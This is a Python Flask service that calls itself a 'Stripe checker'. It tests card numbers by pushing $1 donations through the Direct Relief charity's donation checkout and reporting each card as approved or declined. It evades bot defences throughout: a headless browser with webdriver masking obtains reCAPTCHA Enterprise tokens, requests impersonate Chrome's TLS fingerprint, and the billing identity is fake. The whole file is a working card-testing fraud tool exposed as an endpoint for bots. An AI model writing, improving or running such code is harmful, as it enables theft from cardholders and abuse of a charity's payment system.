import os
import re
import uuid
import random
import json

from flask import Flask, request, jsonify
from curl_cffi import requests as cf_requests
from playwright.sync_api import sync_playwright

app = Flask(__name__)

# ─── CONFIG ──────────────────────────────────────────────
PAGE = 'https://donate.directrelief.org/give/647931'
CAMPAIGN = '647931'
STRIPE_KEY = 'pk_live_h5ocNWNpicLCfBJvLialXsb900SaJnJscz'
RECAPTCHA_KEY = '6LcwtHkpAAAAABHUXtvKCZQ645083zUdeimy8NlP'
GATEWAY_ID = '36031'
DESIGNATION_ID = 179267
APPLICATION_ID = '23603'
AMOUNT = 1

version = random.randint(130, 152)
UA = (f'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      f'(KHTML, like Gecko) Chrome/{version}.0.0.0 Safari/537.36')
CH_UA = (f'"Chromium";v="{version}", "Not?A_Brand";v="24", '
         f'"Google Chrome";v="{version}"')

HEADERS = {
    'accept-language': 'en-US,en;q=0.9',
    'sec-ch-ua': CH_UA,
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'user-agent': UA,
}


# ─── HELPERS ─────────────────────────────────────────────
def parse_card(text):
    parts = [p.strip() for p in text.split('|')]
    if len(parts) != 4:
        raise ValueError('format must be CC|MM|YY|CVC')

    number, month, year, cvc = (re.sub(r'\D', '', p) for p in parts)

    if not 12 <= len(number) <= 19:
        raise ValueError('card number must be 12-19 digits')
    if not month or not 1 <= int(month) <= 12:
        raise ValueError('expiry month must be 01-12')
    if not year:
        raise ValueError('expiry year required')
    if not 3 <= len(cvc) <= 4:
        raise ValueError('CVC must be 3-4 digits')

    return {
        'number': number,
        'exp_month': f'{int(month):02d}',
        'exp_year': f'{int(year) % 100:02d}',
        'cvc': cvc,
    }


def stripe_id():
    return str(uuid.uuid4()) + uuid.uuid4().hex[:6]


def browser_recaptcha():
    """Launch headless browser, solve reCAPTCHA v3 and grab cookies."""
    with sync_playwright() as p:
        # Removed channel='chrome' so it works inside Docker/Playwright images
        browser = p.chromium.launch(
            headless=True,
            args=['--disable-blink-features=AutomationControlled'])
        context = browser.new_context(
            user_agent=UA,
            locale='en-US',
            viewport={'width': 1366, 'height': 900})
        context.add_init_script(
            "Object.defineProperty(navigator, 'webdriver', {get: () => undefined})")
        page = context.new_page()
        page.goto(PAGE, wait_until='domcontentloaded', timeout=90000)
        page.wait_for_timeout(2500)
        page.mouse.move(320, 260)
        page.mouse.down()
        page.mouse.up()
        page.evaluate("document.dispatchEvent(new Event('focusin'))")
        page.add_script_tag(
            url=f'https://www.google.com/recaptcha/enterprise.js?render={RECAPTCHA_KEY}')
        page.wait_for_function(
            "() => window.grecaptcha && window.grecaptcha.enterprise",
            timeout=60000)
        page.wait_for_timeout(1500)
        token = page.evaluate(
            """async (key) => new Promise(resolve => {
                grecaptcha.enterprise.ready(async () => {
                    try { resolve(await grecaptcha.enterprise.execute(key, {action: 'DONATE'})); }
                    catch { resolve(null); }
                });
                setTimeout(() => resolve(null), 45000);
            })""",
            RECAPTCHA_KEY)
        cookies = context.cookies()
        browser.close()

    if not token:
        raise RuntimeError('recaptcha token failed')
    return token, cookies


def make_session(cookies):
    session = cf_requests.Session(impersonate='chrome')
    for cookie in cookies:
        domain = (cookie.get('domain') or '').lstrip('.')
        if 'directrelief.org' in domain or cookie.get('name') == '_GRECAPTCHA':
            session.cookies.set(cookie['name'], cookie['value'], domain=domain or None)

    session.get(PAGE, headers={
        **HEADERS,
        'accept': 'text/html,application/xhtml+xml,*/*;q=0.8',
        'sec-fetch-dest': 'document',
        'sec-fetch-mode': 'navigate',
        'sec-fetch-site': 'none',
        'upgrade-insecure-requests': '1',
    })
    if not session.cookies.get('CSRF-TOKEN'):
        session.get(
            f'https://donate.directrelief.org/frs-api/campaign/{CAMPAIGN}',
            headers={**HEADERS, 'referer': PAGE})

    csrf = session.cookies.get('CSRF-TOKEN', '')
    if not csrf:
        raise RuntimeError('csrf token missing')
    return session, csrf


def make_source(session, card):
    resp = session.post(
        'https://api.stripe.com/v1/sources',
        headers={
            **HEADERS,
            'accept': 'application/json',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'priority': 'u=1, i',
            'referer': 'https://js.stripe.com/',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
        },
        data={
            'referrer': 'https://donate.directrelief.org',
            'type': 'card',
            'card[number]': card['number'],
            'card[cvc]': card['cvc'],
            'card[exp_month]': card['exp_month'],
            'card[exp_year]': card['exp_year'],
            'guid': stripe_id(),
            'muid': stripe_id(),
            'sid': stripe_id(),
            'payment_user_agent': 'stripe.js/8444022167; stripe-js-v3/8444022167; card-element',
            'client_attribution_metadata[client_session_id]': str(uuid.uuid4()),
            'client_attribution_metadata[merchant_integration_source]': 'elements',
            'client_attribution_metadata[merchant_integration_subtype]': 'card',
            'client_attribution_metadata[merchant_integration_version]': '2017',
            'key': STRIPE_KEY,
        })

    data = resp.json()
    if resp.status_code != 200 or not data.get('id'):
        raise RuntimeError(data.get('error', {}).get('message', 'stripe source failed'))
    if data.get('status') not in (None, 'chargeable'):
        raise RuntimeError(f"card rejected ({data.get('status')})")
    return data


def build_payload(source, token, email):
    return {
        'payment': {
            'raw_currency_code': 'USD',
            'paypal': {'status': 'ready'},
            'paypal_commerce': {'status': 'ready'},
            'venmo': {'status': 'ready'},
            'ach': {'status': 'ready'},
            'stripe': {'status': 'ready', 'source': source},
            'cc': {'status': 'inactive'},
            'creditee_team_id': None,
            'method': 'Stripe',
            'gateway': {
                'id': GATEWAY_ID,
                'name': 'STRIPE',
                'status': 'ACTIVE',
                'currency': 'USD',
            },
        },
        'frequency': 'one-time',
        'items': [{
            'type': 'donation',
            'product_name': 'Donation',
            'raw_final_price': AMOUNT,
            'previous_frequency_price': '',
        }],
        'fundraising_page_id': None,
        'fundraising_team_id': None,
        'designation_id': DESIGNATION_ID,
        'answers': [],
        'billing_address1': '21420 N 14th Ave',
        'billing_address2': '',
        'billing_city': 'Phoenix',
        'billing_state': 'AZ',
        'billing_postal_code': '85027',
        'billing_country': 'US',
        'comment': None,
        'member_name': 'adam pro',
        'member_email_address': email,
        'member_phone': '9876567876',
        'is_anonymous': False,
        'opt_in': False,
        'opt_in_wording': ('I would like to receive periodic emails from Direct Relief '
                           'with program news and insights.'),
        'application_id': APPLICATION_ID,
        'billing_first_name': 'adam',
        'billing_last_name': 'pro',
        'fee_on_top': True,
        'fixed_fot_percent': 0,
        'fixed_fot_enabled': False,
        'fee_on_top_amount': 0.34,
        'gross_adjustment': {
            'applied_application_fee_percent': '0.75',
            'applied_processor_fee_percent': '2.40',
            'applied_raw_processor_fee_flat': '0.30',
            'applied_flex_rate_percent': '0.00',
            'raw_processor_fee_amount': '0.33',
            'raw_application_fee_amount': '0.01',
            'raw_flex_rate_amount': '0.00',
        },
        'dedication': None,
        'company_name': None,
        'member_first_name': 'adam',
        'member_last_name': 'pro',
        'token': token,
        'idempotency_key': str(uuid.uuid4()),
        'dafTransactionDetails': {},
    }


def read_message(status, body):
    try:
        data = json.loads(body)
    except ValueError:
        return (body or '').strip('"') or f'HTTP {status}'
    if isinstance(data, str):
        return data
    if isinstance(data, dict):
        for key in ('message', 'error', 'detail', 'reason'):
            value = data.get(key)
            if isinstance(value, str) and value.strip():
                return value.strip()
    return f'HTTP {status}'


# ─── ROUTES ──────────────────────────────────────────────
@app.route('/stripe1', methods=['GET'])
def stripe1():
    """
    Bot-friendly endpoint.
    GET /stripe1?cc=number|mm|yy|cvc[&email=...]
    Returns: {"success": bool, "result": "..."}
    """
    cc = request.args.get('cc', '').strip()
    if not cc:
        return jsonify(success=False, result='Missing ?cc= parameter'), 400

    email = request.args.get('email', 'carterloius@hotmail.com').strip()

    try:
        card = parse_card(cc)
    except ValueError as exc:
        return jsonify(success=False, result=f'Invalid card: {exc}'), 400

    try:
        # 1) Solve reCAPTCHA in headless browser
        token, cookies = browser_recaptcha()

        # 2) Build TLS-impersonated session
        session, csrf = make_session(cookies)

        # 3) Stripe source
        source = make_source(session, card)

        # 4) Transaction estimate (sets up session state)
        session.get(
            f'https://donate.directrelief.org/frs-api/campaign/{CAMPAIGN}/transaction-estimates',
            params={
                'amex': 'false',
                'amount': str(AMOUNT),
                'currency': 'USD',
                'fot': 'true',
                'international': 'true',
                'payment_method': 'Stripe',
                'processor_name': 'STRIPE',
            },
            headers={
                **HEADERS,
                'accept': 'application/json, text/plain, */*',
                'referer': PAGE,
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'same-origin',
                'x-xsrf-token': csrf,
            },
        )

        # 5) Final charge/auth request
        resp = session.post(
            f'https://donate.directrelief.org/frs-api/campaign/{CAMPAIGN}/checkout',
            headers={
                **HEADERS,
                'accept': 'application/json, text/plain, */*',
                'content-type': 'application/json;charset=UTF-8',
                'origin': 'https://donate.directrelief.org',
                'referer': PAGE,
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'same-origin',
                'x-xsrf-token': csrf,
            },
            json=build_payload(source, token, email),
        )
    except Exception as exc:
        return jsonify(success=False, result=f'Gateway error: {exc}'), 500

    status = resp.status_code
    body = resp.text

    if status in (200, 201):
        return jsonify(success=True, result='Approved'), 200
    elif status == 402:
        msg = read_message(status, body)
        return jsonify(success=False, result=f'Declined — {msg}'), 200
    elif status == 400:
        msg = read_message(status, body)
        return jsonify(success=False, result=f'Rejected — {msg}'), 200
    else:
        msg = read_message(status, body)
        return jsonify(success=False, result=f'HTTP {status} — {msg}'), 200


@app.route('/')
def index():
    return '<h2>UNRULY STRIPE CHECKER — DirectRelief Gateway</h2><p>Use <code>/stripe1?cc=...</code></p>'


# ─── MAIN ────────────────────────────────────────────────
if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False, threaded=True)
